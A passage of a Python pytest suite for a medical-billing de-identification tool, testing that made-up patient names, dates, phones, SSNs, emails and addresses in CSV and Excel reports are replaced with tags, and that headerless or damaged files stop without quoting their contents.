    lines = ['Enc#,Patient Name,Payer Name,Enc Referring,DOS,Pay Amt,Notes']
    people = ['"Quellwright, Zorvia"', '"Tavisholt, Ambrel"', '"Brennavar, Quenna M."', '"Oskendale, Tobrin"']
    payers = ['SAMPLE PLAN A', 'QUELLWRIGHT ZORVIA', 'SAMPLE PLAN B', 'SAMPLE PLAN A']
    refs = ['SAMPLE PROVIDER ONE MD', 'SAMPLE PROVIDER TWO PA', 'Dr. Ambrel Tavisholt', 'SAMPLE PROVIDER ONE MD']
    notes = ['called back', 'zorvia called about tobrin', 'Signature: Quenna M. Brennavar', 'Patient: TOBRIN OSKENDALE paid']
    for n in range(8):
        k = n % 4
        lines.append('%d,%s,%s,%s,01/%02d/2026,10.00,%s' % (9900 + n, people[k], payers[k], refs[k], n + 1, notes[k]))
    return 'across.csv', ('\n'.join(lines) + '\n').encode()


NAMES_ACROSS = re.compile('Zorvia|Quellwright|Ambrel|Tavisholt|Quenna|Brennavar|Tobrin|Oskendale', re.I)


def test_names_from_any_row_go_from_kept_text_and_kept_payer_and_provider_cells():
    name, data = across_file()
    f = di.run(name, data, {'Notes': 'keep'}, 3)
    text = pick(f, '-deidentified.csv')
    assert not NAMES_ACROSS.search(text), text
    out = table(text)
    assert {r[out[0].index('Payer Name')] for r in out[1:]} == {'SAMPLE PLAN A', 'SAMPLE PLAN B', '[name] [name]'}
    assert {r[out[0].index('Enc Referring')] for r in out[1:]} == {'SAMPLE PROVIDER ONE MD', 'SAMPLE PROVIDER TWO PA',
                                                                  'Dr. [name] [name]'}
    rec = pick(f, '-deid-record.txt')
    assert 'Every name word found in the file\'s name columns became [name], in any alphabet.' in rec


def test_a_single_name_word_in_a_payer_cell_stays():
    lines = ['Enc#,Patient Name,Payer Name'] + ['%d,"Cross, Zorvia",SAMPLE BLUE CROSS PLAN' % (9950 + n) for n in range(3)]
    out = table(pick(di.run('cross.csv', ('\n'.join(lines) + '\n').encode(), None, 3), '-deidentified.csv'))
    assert {r[1] for r in out[1:]} == {'SAMPLE BLUE CROSS PLAN'}, 'a payer word that is also a surname stays'


@pytest.mark.parametrize('cell,want', [
    ('Signature: Zorvia M. Quellwright', 'Signature: [name]'), ('Signed: ZORVIA QUELLWRIGHT on file', 'Signed: [name] on file'),
    ('pt: Zorvia Quellwright', 'pt: [name]'), ('Name: Quellwright, Zorvia', 'Name: [name]'),
    ('Guarantor: Ambrel Tavisholt paid', 'Guarantor: [name] paid'), ('Parent: Quenna Brennavar', 'Parent: [name]'),
    ('Mother: Ilsevy Pirrowyn', 'Mother: [name]'), ('Father: Тобрин Оскендейл', 'Father: [name]'),
    ('Patient: paid in full', 'Patient: paid in full')])
def test_a_labeled_name_goes_from_any_kept_column(cell, want):
    lines = ['Enc#,Payer Name,Pay Amt', '9990,"%s",10.00' % cell] + ['%d,SAMPLE PLAN A,10.00' % (9991 + n) for n in range(9)]
    out = table(pick(di.run('label.csv', ('\n'.join(lines) + '\n').encode('utf-8'), None, 3), '-deidentified.csv'))
    assert want in {r[1] for r in out[1:]}


TRAPS = {'01/02/1980': '[date]', '1980-01-02': '[date]', 'Jan 2 1980': '[date]', '555-555-5555': '[phone]',
         '5555555555': '[number]', '(555) 555-5555': '[phone]', '123-45-6789': '[number]', '123456789': '[number]',
         'jane.doe@example.com': '[email]', '1234 Elm Street': '[address]', '77 N Oak Ave Apt 4': '[address]',
         'PO Box 4471': '[address]', '12 Sample Blvd.': '[address]'}


@pytest.mark.parametrize('trap', list(TRAPS))
def test_planted_traps_inside_kept_text(trap):
    for keep in ({'Remark': 'keep'}, {}):
        lines = ['Enc#,Payer Name,Remark,Pay Amt', '9800,"SAMPLE PLAN A see %s","x %s y",10.00' % (trap, trap)] + [
            '%d,SAMPLE PLAN A,y,10.00' % (9801 + n) for n in range(9)]
        out = table(pick(di.run('trap.csv', ('\n'.join(lines) + '\n').encode(), keep, 3), '-deidentified.csv'))
        row = next(r for r in out[1:] if 'see' in r[1])
        assert row[1] == 'SAMPLE PLAN A see ' + TRAPS[trap], (trap, row)
        if keep:
            assert row[2] == 'x %s y' % TRAPS[trap], (trap, row)


def test_planted_trap_columns_drop_and_ages_over_89_read_90_plus():
    lines = ['Enc#,DOB,Patient Phone,SSN,Email,Address,Age,Pay Amt'] + [
        '%d,%s,(555) 555-5555,123-45-6789,jane.doe@example.com,1234 Elm Street,%s,10.00' % (9700 + n, d, a)
        for n, (d, a) in enumerate([('01/02/1930', '92'), ('1980-01-02', '45'), ('Jan 2 1980', '89'), ('01/02/1980', '90')])]
    out = table(pick(di.run('cols.csv', ('\n'.join(lines) + '\n').encode(), None, 3), '-deidentified.csv'))
    assert out[0] == ['Enc#', 'Age', 'Pay Amt']
    assert sorted(r[1] for r in out[1:]) == ['45', '89', '90+', '90+']


def traps_file():
    """Every planted trap and labeled name in a payer column and a remark column, one per row. Sample data."""
    cells = list(TRAPS) + ['Signature: Zorvia M. Quellwright', 'Father: Тобрин Оскендейл', 'Patient: paid in full']
    lines = ['Enc#,Payer Name,Remark,Pay Amt'] + ['%d,"SAMPLE PLAN A see %s","x %s y",10.00' % (9600 + n, c, c)
                                                  for n, c in enumerate(cells)]
    lines += ['%d,SAMPLE PLAN A,y,10.00' % (9650 + n) for n in range(30)]
    return 'traps.csv', ('\n'.join(lines) + '\n').encode('utf-8')


# ---------- round 1 review of the follow-up. Every name and row is made up. ----------
def split_file():
    lines = ['Enc#,First Name,Last Name,Payer Name,Enc Referring,DOS,Pay Amt']
    people = [('Zorvia', 'Quellwright'), ('Ambrel', 'Tavisholt'), ('Quenna', 'Brennavar')]
    for n in range(9):
        first, last = people[n % 3]
        payer = 'QUELLWRIGHT ZORVIA' if n % 3 == 1 else 'SAMPLE PLAN A'
        ref = 'Dr. Ambrel Tavisholt' if n % 3 == 2 else 'Dr. Zorvia Marie Quellwright' if n % 3 == 1 else 'SAMPLE PROVIDER ONE MD'
        lines.append('%d,%s,%s,%s,%s,01/%02d/2026,10.00' % (9500 + n, first, last, payer, ref, n + 1))
    return 'split.csv', ('\n'.join(lines) + '\n').encode()


def test_rr1_split_name_columns_hide_full_names_in_kept_cells():
    name, data = split_file()
    text = pick(di.run(name, data, None, 3), '-deidentified.csv')
    assert not re.search('Quellwright|Tavisholt|Zorvia|Ambrel', text, re.I), text


@pytest.mark.parametrize('head,val,payer,want', [
    ('Employer Name', 'State of Texas', 'Sample Health of Texas', 'Sample Health of Texas'),
    ('Patient Name', '"De La Zorvia, Quenna"', 'Clinica De La Sample', 'Clinica De La Sample'),
    ('Patient Name', '"De La Zorvia, Quenna"', 'QUENNA DE LA ZORVIA', '[name] DE LA [name]')])
def test_rr1_joining_words_and_employers_make_no_name_pair(head, val, payer, want):
    lines = ['Enc#,%s,Payer Name,Pay Amt' % head] + ['%d,%s,%s,10.00' % (9400 + n, val, payer) for n in range(3)]
    out = table(pick(di.run('org.csv', ('\n'.join(lines) + '\n').encode(), None, 3), '-deidentified.csv'))
    assert {r[1] for r in out[1:]} == {want}


@pytest.mark.parametrize('head,cell', [('Procedure', '76497 UNLISTED CT PROCEDURE'), ('Procedure', '38792 SENTINEL LN INJECTION'),
                                       ('Rendering Provider', '1042 SAMPLE PROVIDER DR'), ('Location', '100 Sample St Office')])
def test_rr1_codes_providers_and_locations_keep_street_words(head, cell):
    lines = ['Enc#,%s,Pay Amt' % head] + ['%d,%s,10.00' % (9300 + n, cell) for n in range(3)]
    out = table(pick(di.run('st.csv', ('\n'.join(lines) + '\n').encode(), None, 3), '-deidentified.csv'))
    assert {r[1] for r in out[1:]} == {cell}


@pytest.mark.parametrize('cell', ['Signature: Z.Quellwright', 'Signature: Zorvia M.Quellwright', 'Patient: Zorvia de la Quellwright',
                                  'Name: Quellwright , Zorvia', 'Patient: Zorvia Ilsevy Quenna Marie Ambrel Quellwright',
                                  'Patient: Zorvia Quellwright'])
def test_rr1_a_labeled_name_goes_whole(cell):
    lines = ['Enc#,Payer Name,Pay Amt', '9990,"%s",10.00' % cell] + ['%d,SAMPLE PLAN A,10.00' % (9991 + n) for n in range(9)]
    out = table(pick(di.run('label2.csv', ('\n'.join(lines) + '\n').encode('utf-8'), None, 3), '-deidentified.csv'))
    got = {r[1] for r in out[1:]} - {'SAMPLE PLAN A'}
    assert len(got) == 1 and not re.search('Quellwright|Zorvia', got.pop())


@pytest.mark.parametrize('addr,want', [('1234-B Elm St', '[address]'), ('1234 1/2 Elm St', '[address]'),
                                       ('Post Office Box 4471', '[address]'), ('12 Oak Loop', '[address]'), ('88 Sample Plaza', '[address]')])
def test_rr1_more_street_shapes_in_text_kept_by_hand(addr, want):
    lines = ['Enc#,Remark', '9200,"x %s y"' % addr]
    out = table(pick(di.run('more.csv', ('\n'.join(lines) + '\n').encode(), {'Remark': 'keep'}, 3), '-deidentified.csv'))
    assert out[1][1] == 'x %s y' % want


def rr1_file():
    """Round 1 shapes in one file: labeled names with initials, joining words and no-break spaces, street shapes, codes
    and provider cells with street words, and a joining-word name. Sample data."""
    cells = ['Signature: Z.Quellwright', 'Patient: Zorvia de la Quellwright', 'Name: Quellwright , Zorvia',
             'Patient:\u00a0Zorvia Quellwright', '1234-B Elm St', '1234 1/2 Elm St', 'Post Office Box 4471', '12 Oak Loop',
             '76497 UNLISTED CT PROCEDURE', '1042 SAMPLE PROVIDER DR', 'QUENNA DE LA ZORVIA', 'Clinica De La Sample']
    lines = ['Enc#,Patient Name,Employer Name,Payer Name,Procedure,Remark,Pay Amt']
    for n, c in enumerate(cells):
        lines.append('%d,"De La Zorvia, Quenna",State of Texas,"%s","%s","%s",10.00' % (9100 + n, c, c, c))
    lines += ['%d,"Pirrowyn, Ilsevy",State of Texas,Sample Health of Texas,99213,y,10.00' % (9150 + n) for n in range(30)]
    return 'rr1.csv', ('\n'.join(lines) + '\n').encode('utf-8')


# ---------- round 2 review of the follow-up. Every name and row is made up. ----------
@pytest.mark.parametrize('head,val,cell', [('Patient Name', '"Das, Zorvia"', 'ZORVIA DAS'), ('Patient Name', '"Le, Van"', 'VAN LE'),
                                           ('Patient Name', '"Le, Zorvia"', 'LE ZORVIA'), ('Patient Name', '"De, Zorvia"', 'Dr. Zorvia De'),
                                           ('First Name,Last Name', 'Zorvia,Das', 'DAS ZORVIA'),
                                           ('Given Name,Surname', 'Zorvia,Quellwright', 'QUELLWRIGHT ZORVIA')])
def test_rr2_names_with_joining_words_and_surname_columns_are_hidden(head, val, cell):
    lines = ['Enc#,%s,Enc Referring,Pay Amt' % head]
    lines += ['%d,%s,%s,10.00' % (9000 + n, val if n == 0 else '"Pirrowyn, Ilsevy"' if ',' not in head else 'Ilsevy,Pirrowyn',
                                  'SAMPLE PROVIDER ONE MD' if n == 0 else cell) for n in range(3)]
    out = table(pick(di.run('join.csv', ('\n'.join(lines) + '\n').encode(), None, 3), '-deidentified.csv'))
    assert cell not in {r[1] for r in out[1:]}, out


def joins_file():
    """Names that are or hold joining words, a Given Name and Surname pair, and cells that must stay. Sample data."""
    rows = [('"Das, Zorvia"', 'Zorvia', 'Das', 'ZORVIA DAS'), ('"Le, Van"', 'Van', 'Le', 'VAN LE'),
            ('"De La Zorvia, Quenna"', 'Quenna', 'De La Zorvia', 'Clinica De La Sample'),
            ('"Cross, Ambrel"', 'Ambrel', 'Cross', 'SAMPLE BLUE CROSS PLAN'), ('"Le, Zorvia"', 'Zorvia', 'Le', 'Dr. Zorvia Le')]
    lines = ['Enc#,Patient Name,Given Name,Surname,Payer Name,Enc Referring,Pay Amt']
    for n in range(10):
        a, b, c, d = rows[n % 5]
        e, f, g, h = rows[(n + 1) % 5]
        lines.append('%d,%s,%s,%s,%s,%s,10.00' % (9050 + n, a, b, c, h, h))
    return 'joins.csv', ('\n'.join(lines) + '\n').encode()


# ---------- joining words count only at the end of a name part. Every name and row is made up. ----------
REPLACED = [('"Das, Zorvia"', 'ZORVIA DAS', '[name] [name]'), ('"Le, Van"', 'VAN LE', '[name] [name]'),
            ('"Le, Zorvia"', 'LE ZORVIA', '[name] [name]'), ('"De, Zorvia"', 'Dr. Zorvia De', 'Dr. [name] [name]'),
            ('"De La Zorvia, Quenna"', 'QUENNA DE LA ZORVIA', '[name] DE LA [name]')]
KEPT = [('"De La Zorvia, Quenna"', 'Hospital Santa Quenna de la Sample'), ('"De La Zorvia, Quenna"', 'Santa Zorvia Clinica Popular de Salud'),
        ('Zorvia and Ambrel Tavisholt', 'TAVISHOLT AND SAMPLE ORTHOPEDICS'), ('"De La Zorvia, Quenna"', 'Clinica De La Sample'),
        ('"Van Quellwright, Zorvia"', 'Sample Van Lines Clinic'), ('"Das, Zorvia"', 'Clinica Zorvia de Salud'),
        ('"De La Zorvia, Quenna"', 'Sample Health of Texas'), ('"Cross, Zorvia"', 'SAMPLE BLUE CROSS PLAN')]


def joining_file(patient, cell):
    lines = ['Enc#,Patient Name,Enc Referring,DOS,Pay Amt'] + [
        '%d,%s,"%s",01/%02d/2026,10.00' % (8900 + n, patient, cell, n + 1) for n in range(4)]
    return ('\n'.join(lines) + '\n').encode()


@pytest.mark.parametrize('patient,cell,want', REPLACED)
def test_joining_word_names_are_replaced(patient, cell, want):
    out = table(pick(di.run('j.csv', joining_file(patient, cell), None, 3), '-deidentified.csv'))
    assert {r[1] for r in out[1:]} == {want}


@pytest.mark.parametrize('patient,cell', KEPT)
def test_joining_words_leading_into_a_word_make_no_pair(patient, cell):
    out = table(pick(di.run('j.csv', joining_file(patient, cell), None, 3), '-deidentified.csv'))
    assert {r[1] for r in out[1:]} == {cell}


def test_a_full_name_split_across_parts_with_joining_words():
    lines = ['Enc#,First Name,Last Name,Enc Referring,Pay Amt'] + ['%d,Zorvia,Das,DAS ZORVIA,10.00' % (8950 + n) for n in range(3)]
    out = table(pick(di.run('j2.csv', ('\n'.join(lines) + '\n').encode(), None, 3), '-deidentified.csv'))
    assert {r[1] for r in out[1:]} == {'[name] [name]'}


def joining_cells_file():
    """Every replaced and kept joining-word cell, each under its own patient, and a cell that only the watcher stops."""
    rows = [(p, c) for p, c, _ in REPLACED] + KEPT + [('"Das, Zorvia"', 'Sample Das Clinic of Zorvia')]
    lines = ['Enc#,Patient Name,Enc Referring,Payer Name,Pay Amt'] + [
        '%d,%s,"%s","%s",10.00' % (8800 + n, p, c, c) for n, (p, c) in enumerate(rows)]
    return 'joining.csv', ('\n'.join(lines) + '\n').encode()


# ---------- the fallback: a row whose names give fewer than two counted words pairs all its words, except two
# joining words together. Every name and row is made up. ----------
FALLBACK = [('Van Zorvia', 'VAN ZORVIA', '[name] [name]'), ('Van Zorvia', 'Dr. Van Zorvia', 'Dr. [name] [name]'),
            ('Van Zorvia', 'ZORVIA, VAN', '[name], [name]'), ('Das Zorvia', 'DAS ZORVIA', '[name] [name]'),
            ('Das Zorvia', 'ZORVIA DAS', '[name] [name]'), ('Le Zorvia', 'LE ZORVIA', '[name] [name]'),
            ('Del Zorvia', 'DEL ZORVIA', '[name] [name]'), ('Von Zorvia', 'VON ZORVIA', '[name] [name]'),
            ('Le Van Zorvia', 'LE VAN ZORVIA', '[name] [name] [name]')]


@pytest.mark.parametrize('patient,cell,want', FALLBACK)
def test_a_name_with_too_few_counted_words_pairs_all_its_words(patient, cell, want):
    out = table(pick(di.run('f.csv', joining_file(patient, cell), None, 3), '-deidentified.csv'))
    assert {r[1] for r in out[1:]} == {want}


def test_the_fallback_cost_a_joining_word_beside_the_name_goes_too():
    """Accepted cost: for a patient named Van Zorvia, Zorvia Van Lines loses Van as well."""
    out = table(pick(di.run('f.csv', joining_file('Van Zorvia', 'Zorvia Van Lines'), None, 3), '-deidentified.csv'))
    assert {r[1] for r in out[1:]} == {'[name] [name] Lines'}


@pytest.mark.parametrize('patient,cell', KEPT + [('Das Zorvia', 'Sample Das Clinic of Zorvia')])
def test_earlier_kept_cells_and_the_far_apart_case_stay_with_the_fallback(patient, cell):
    out = table(pick(di.run('f.csv', joining_file(patient, cell), None, 3), '-deidentified.csv'))
    assert {r[1] for r in out[1:]} == {cell}


def fallback_file():
    """Every fallback cell, its cost case and the kept and replaced cells from before, each under its own patient."""
    rows = [(p, c) for p, c, _ in FALLBACK + REPLACED] + KEPT + [('Van Zorvia', 'Zorvia Van Lines'),
                                                                ('Das Zorvia', 'Sample Das Clinic of Zorvia')]
    lines = ['Enc#,Patient Name,Enc Referring,Payer Name,Pay Amt'] + [
        '%d,%s,"%s","%s",10.00' % (8700 + n, p, c, c) for n, (p, c) in enumerate(rows)]
    return 'fallback.csv', ('\n'.join(lines) + '\n').encode()


# A file with no header row: its first full row is a patient's line and must never become the column headers, since
# the record and the copy print headers. Made-up rows only.
def headerless(first, rows=12):
    lines = [first] if first else []
    for n in range(rows):
        lines.append('"Samplemer%s, Quenna",A%05d,03/%02d/2026,Office visit,SAMPLE PLAN A,Paid' % ('xyzw'[n % 4], 80000 + n, n + 1))
    return ('\n'.join(lines) + '\n').encode()


NO_HEADER_CASES = {     # each line but the last four holds words that name a column (claim, service, payments) in half
                        # of its six cells, so only its own rule stops it. The next three test that rule itself, and
                        # the last puts a title line above the first patient line.
    'a date': 'Quorvel Priya,X1,01/14/2026,Insurance claim,Service,Payments',
    'a long number': 'Quorvel Priya,A100200,Jan,Insurance claim,Service,Payments',
    'a value repeated below': 'Quorvel Priya,Claim,Payments,Insurance claim,SAMPLE PLAN A,Paid',
    'a Last, First name': '"Quorvel, Priya",X1,Jan,Insurance claim,Service,Payments',
    'a phone number': 'Quorvel Priya,805-555-0101,Jan,Insurance claim,Service,Payments',
    'a two-word last name': '"De La Quorvel, Priya",X1,Jan,Insurance claim,Service,Payments',
    'a suffix': '"Quorvel Jr., Priya",X1,Jan,Insurance claim,Service,Payments',
    'a curly apostrophe': '"O\u2019Quorvel, Priya",X1,Jan,Insurance claim,Service,Payments',
    'a surname that is a header word': '"Price, Priya",X1,Jan,Insurance claim,Service,Payments',
    'a day-month date': 'Quorvel Priya,X1,14-Mar-26,Insurance claim,Service,Payments',
    'a written-out date': 'Quorvel Priya,X1,"Mar 14, 2026",Insurance claim,Service,Payments',
    'a year-first date': 'Quorvel Priya,X1,2026/03/14,Insurance claim,Service,Payments',
    'a date after a word': 'Quorvel Priya,X1,DOB 3/14/62,Insurance claim,Service,Payments',
    'a dotted date': 'Quorvel Priya,X1,3.14.2026,Insurance claim,Service,Payments',
    'a comma before a suffix': '"Quorvel, Jr., Priya",X1,Jan,Insurance claim,Service,Payments',
    'a suffix at the end': '"Quorvel, Priya, Jr",X1,Jan,Insurance claim,Service,Payments',
    'a nickname': '"Quorvel, Priya (Pri)",X1,Jan,Insurance claim,Service,Payments',
    'a quoted nickname': '"Quorvel, Priya ""Pri""",X1,Jan,Insurance claim,Service,Payments',
    'a semicolon': 'Quorvel; Priya,X1,Jan,Insurance claim,Service,Payments',
    'a backtick apostrophe': '"O`Quorvel, Priya",X1,Jan,Insurance claim,Service,Payments',
    'a no-break space': '"Quorvel,\u00a0Priya",X1,Jan,Insurance claim,Service,Payments',
    'another alphabet': '"\u738b, \u5c0f\u660e",X1,Jan,Insurance claim,Service,Payments',
    'a date run together': 'Quorvel Priya,X1,14MAR1962,Insurance claim,Service,Payments',
    'a short date run together': 'Quorvel Priya,X1,14Mar62,Insurance claim,Service,Payments',
    'a date with slashes and a month': 'Quorvel Priya,X1,14/Mar/1962,Insurance claim,Service,Payments',
    'a date with dots and a month': 'Quorvel Priya,X1,14.Mar.1962,Insurance claim,Service,Payments',
    'a month-first date with dashes': 'Quorvel Priya,X1,Mar-14-1962,Insurance claim,Service,Payments',
    'an ordinal date': 'Quorvel Priya,X1,14th March 1962,Insurance claim,Service,Payments',
    'a year-first dotted date': 'Quorvel Priya,X1,1962.03.14,Insurance claim,Service,Payments',
    'a date with spaces': 'Quorvel Priya,X1,3 14 1962,Insurance claim,Service,Payments',
    'a street address': 'Quorvel Priya,X1,12 Elm St,Insurance claim,Service,Payments',
    'a PO box': 'Quorvel Priya,X1,PO Box 44,Insurance claim,Service,Payments',
    'one word that names a column in six cells': 'Quorvel Priya,X1,Jan,Insurance claim,Sample Plan B,Pending',
    'two words that name a column in six cells': 'Quorvel Priya,X1,Jan,Insurance claim,Service,Pending',
    'no word that names a column': 'Quorvel Priya,Office visit,Sample Plan B,Dr Vale,Paid,Quenna',
    'under a title line': None,
}


def no_header_file(case):
    if case == 'under a title line':
        return ('Sample Practice report\n').encode() + headerless(None)
    return headerless(NO_HEADER_CASES[case])


@pytest.mark.parametrize('case', list(NO_HEADER_CASES))
def test_a_file_with_no_header_row_stops_without_quoting_a_cell(case):
    with pytest.raises(di.NoHeaderRow) as e:
        di.run('report.csv', no_header_file(case), None, 7)
    assert str(e.value) == di.NO_HEADER
    assert not re.search(r'Quorvel|Samplemer|Quenna|Priya|Price|[0-9]{2}', str(e.value))


TRUE_HEADS = {'last first': 'Enc#,DOS,Patient Name (Last, First),CPT,Payer Name,Pay Amt',
              'bare last first': 'Enc#,DOS,"Last, First",CPT,"Payer Name, Primary",Pay Amt',
              'city state zip': 'Enc#,DOS,Last Name,CPT,Payer Name,"City, State Zip"',
              'underscores': 'encounter_id,date_of_service,patient_name,cpt_code,payer_name,paid_amount',
              'capitals': 'CLAIM_ID,SERVICE_DATE,PATIENT_NAME,CPT_CODE,PAYER_NAME,PAID_AMOUNT',
              'camel case': 'EncounterId,DateOfService,PatientName,CptCode,PayerName,PaidAmount',
              'numbered': 'Enc#,DOS,Last Name,CPT (1),Payer Name,Pay Amt',
              'commas': 'Enc#,"Date, Posted","Last, First, MI",CPT,"City, State, Zip","Charges, Total"',
              'address': 'Enc#,DOS,"Address, City",CPT,Payer Name,Pay Amt',
              'billing system': 'Enc#,DOS,Payer Name,CPT,Tran Status,Billed Amt,Unit Price,Aprv Amt,Pay Amt,Pat Amt,'
                                'Alwd Amt,Ded Amt,Diag 1,Diag 2,Place Of Serv,Proc Dt,Create Dt,Enc Rendering,Lst Bill Dt,'
                                'Still open?,CPT Description,Track Desc,Tran Cd,Rsn Cds/Remarks,Tran Dt,Source,Sv It Desc,'
                                'Fin Class,Enc Referring'}


@pytest.mark.parametrize('case', ['repeated', 'repeated, trailing blank', 'repeated, numbered'] + list(TRUE_HEADS))
def test_true_header_rows_still_pass(case):
    head = TRUE_HEADS.get(case, TRUE_HEADS['numbered'] if 'numbered' in case else 'Enc#,DOS,Last Name,CPT,Payer Name,Pay Amt')
    lines = [head]
    width = len(next(csv.reader([head])))
    for n in range(12):
        if n == 6 and case.startswith('repeated'):
            lines.append(head + (',' if 'trailing' in case else ''))    # the header printed again on page two
        lines.append('%d,03/%02d/2026,"Samplemer, Quenna",99214,SAMPLE PLAN A,82.00' % (5100 + n, n + 1) + ',' * (width - 6))
    f = di.run('report.csv', ('\n'.join(lines) + '\n').encode(), None, 7)
    rec = pick(f, '-deid-record.txt')
    assert 'Samplemer' not in rec and 'Quenna' not in rec


@pytest.mark.parametrize('case', list(NO_HEADER_CASES))
def test_page_stops_on_a_file_with_no_header_row_like_the_script(browser, case):
    ctx, page, log = open_page(browser, PAGE.as_uri())
    msg = page.evaluate("""async ([b64]) => {
        const u8 = Uint8Array.from(atob(b64), c => c.charCodeAt(0));
        try { await window.deidentify.run('report.csv', u8, {}, 42); return 'ran'; } catch (e) { return e.message; } }""",
                        [base64.b64encode(no_header_file(case)).decode()])
    ctx.close()
    assert msg == di.NO_HEADER


@pytest.mark.parametrize('case', list(TRUE_HEADS))
def test_page_matches_script_on_true_header_rows(browser, case):
    head = TRUE_HEADS[case]
    width = len(next(csv.reader([head])))
    lines = [head] + ['%d,03/%02d/2026,"Samplemer, Quenna",99214,SAMPLE PLAN A,82.00' % (5100 + n, n + 1) + ',' * (width - 6)
                      for n in range(12)]
    data = ('\n'.join(lines) + '\n').encode()
    py = di.run('report.csv', data, {}, 42)
    ctx, page, log = open_page(browser, PAGE.as_uri())
    js = page.evaluate("""async ([b64]) => {
        const u8 = Uint8Array.from(atob(b64), c => c.charCodeAt(0));
        return (await window.deidentify.run('report.csv', u8, {}, 42)).files; }""", [base64.b64encode(data).decode()])
    ctx.close()
    assert js == py


# ---------- damaged and oddly shaped files: each stops with a fixed message or reads as it should ----------
def _xlsx_parts(data=None):
    import zipfile
    z = zipfile.ZipFile(io.BytesIO(data or SAMPLE_XLSX.read_bytes()))
    return {n: z.read(n) for n in z.namelist()}


def _xlsx_from(parts):
    import zipfile
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, 'w', zipfile.ZIP_DEFLATED) as z:
        for n, b in parts.items():
            z.writestr(n, b)
    return buf.getvalue()


DAMAGED = ['cut off', 'not a workbook', 'no workbook part', 'a broken tag', 'a string number past the end',
           'a name where a string number belongs', 'a column past the last one']


def damaged_xlsx(kind):
    """The sample workbook, damaged one way. Made-up rows."""
    raw = SAMPLE_XLSX.read_bytes()
    if kind == 'cut off':
        return raw[:len(raw) // 2]
    if kind == 'not a workbook':
        return b'PK' + b'Quorvel Priya,A100200\r\n' * 3
    parts = _xlsx_parts()
    sheet = parts['xl/worksheets/sheet1.xml']
    if kind == 'no workbook part':
        del parts['xl/workbook.xml']
    elif kind == 'a broken tag':
        parts['xl/worksheets/sheet1.xml'] = sheet.replace(b'</row>', b'</rw>', 1)
    elif kind == 'a string number past the end':
        parts['xl/worksheets/sheet1.xml'] = sheet.replace(b'<c r="B4" t="s"><v>1</v>', b'<c r="B4" t="s"><v>99999</v>', 1)
    elif kind == 'a name where a string number belongs':
        parts['xl/worksheets/sheet1.xml'] = sheet.replace(b'<c r="B4" t="s"><v>1</v>', b'<c r="B4" t="s"><v>Quorvel Priya</v>', 1)
    elif kind == 'a column past the last one':
        parts['xl/worksheets/sheet1.xml'] = sheet.replace(b'r="B5"', b'r="XFE5"', 1)
    return _xlsx_from(parts)


@pytest.mark.parametrize('kind', DAMAGED)
def test_a_damaged_excel_file_stops_with_a_fixed_message(kind):
    with pytest.raises(di.Stopped) as e:
        di.run('report.xlsx', damaged_xlsx(kind), None, 7)
    assert str(e.value) == di.UNREADABLE and di.stop_text(e.value) == di.UNREADABLE
    assert e.value.__cause__ is None and e.value.__suppress_context__, 'the reader error is never shown with it'


def test_the_command_line_stops_without_quoting_the_file(tmp_path):
    bad = tmp_path / 'report.xlsx'
    bad.write_bytes(damaged_xlsx('a name where a string number belongs'))
    r = subprocess.run([sys.executable, str(ROOT / 'deidentify.py'), str(bad), '--out', str(tmp_path / 'out')],
                       capture_output=True, text=True)
    assert r.returncode == 1 and r.stdout == ''
    assert r.stderr == 'Stopped: %s. Nothing was written.\n' % di.UNREADABLE
    assert not (tmp_path / 'out').exists()


def out_of_order_xlsx():
    """The sample workbook with the cells of each data row written last column first. Excel places a cell by its
    column letter, wherever it sits in the row."""
    parts = _xlsx_parts()
    sheet = parts['xl/worksheets/sheet1.xml'].decode()

    def flip(m):
        cells = re.findall(r'<c [^>]*?(?:/>|>.*?</c>)', m.group(2))
        return m.group(1) + ''.join(reversed(cells)) + '</row>'
    parts['xl/worksheets/sheet1.xml'] = re.sub(r'(<row r="(?:[5-9]|[1-9][0-9]+)"[^>]*>)(.*?)</row>', flip, sheet).encode()
    return 'report.xlsx', _xlsx_from(parts)


def hidden_first_xlsx():
    """The sample workbook with an empty hidden sheet placed before the report."""
    parts = _xlsx_parts()
    parts['xl/workbook.xml'] = parts['xl/workbook.xml'].replace(
        b'<sheets>', b'<sheets><sheet name="Lookup" sheetId="2" state="hidden" r:id="rId9"/>', 1)
    parts['xl/_rels/workbook.xml.rels'] = parts['xl/_rels/workbook.xml.rels'].replace(
        b'</Relationships>', b'<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/'
        b'relationships/worksheet" Target="worksheets/sheet9.xml"/></Relationships>', 1)
    parts['xl/worksheets/sheet9.xml'] = (b'<?xml version="1.0" encoding="UTF-8"?><worksheet xmlns="http://schemas.'
                                         b'openxmlformats.org/spreadsheetml/2006/main"><sheetData/></worksheet>')
    return 'report.xlsx', _xlsx_from(parts)


@pytest.mark.parametrize('make', [out_of_order_xlsx, hidden_first_xlsx])
def test_excel_files_written_another_way_read_like_the_sample(make):
    name, data = make()
    assert di.run(name, data, None, 5) == di.run(name, SAMPLE_XLSX.read_bytes(), None, 5)


def utf16_file():
    return 'report.csv', SAMPLE_CSV.read_text().encode('utf-16')


def test_a_utf16_csv_reads_like_the_utf8_one():
    name, data = utf16_file()
    assert data[:2] in (b'\xff\xfe', b'\xfe\xff')
    assert di.run(name, data, None, 5) == di.run(name, SAMPLE_CSV.read_bytes(), None, 5)


def wide_file(cell='Quorvel, Priya'):
    lines = ['Enc#,Patient Name,Payer Name,DOS,CPT,Pay Amt']
    for n in range(6):
        who = cell if n == 2 else '"Samplemer, Quenna"'
        lines.append('%d,%s,SAMPLE PLAN A,03/%02d/2026,99214,82.00' % (8900 + n, who, n + 1))
    return 'report.csv', ('\n'.join(lines) + '\n').encode()


def test_a_csv_row_with_more_cells_than_the_header_stops():
    name, data = wide_file()
    with pytest.raises(di.Stopped) as e:
        di.run(name, data, None, 7)
    assert str(e.value) == di.EXTRA_CELLS % 4 and di.stop_text(e.value) == str(e.value)
    assert not re.search('Quorvel|Priya|Samplemer', str(e.value))
    name, data = wide_file('"Quorvel, Priya"')
    trailing = data.replace(b'82.00\n', b'82.00,,\n')            # empty cells past the header are fine
    assert table(pick(di.run(name, trailing, None, 7), '-deidentified.csv'))[0] == ['Enc#', 'Payer Name', 'DOS', 'CPT', 'Pay Amt']


def repeated_header_file():
    head = 'Enc#,Patient Name,Payer Name,DOS,CPT,Pay Amt'
    lines = [head]
    for n in range(10):
        if n == 5:
            lines += ['', head]                                  # the header printed again on page two
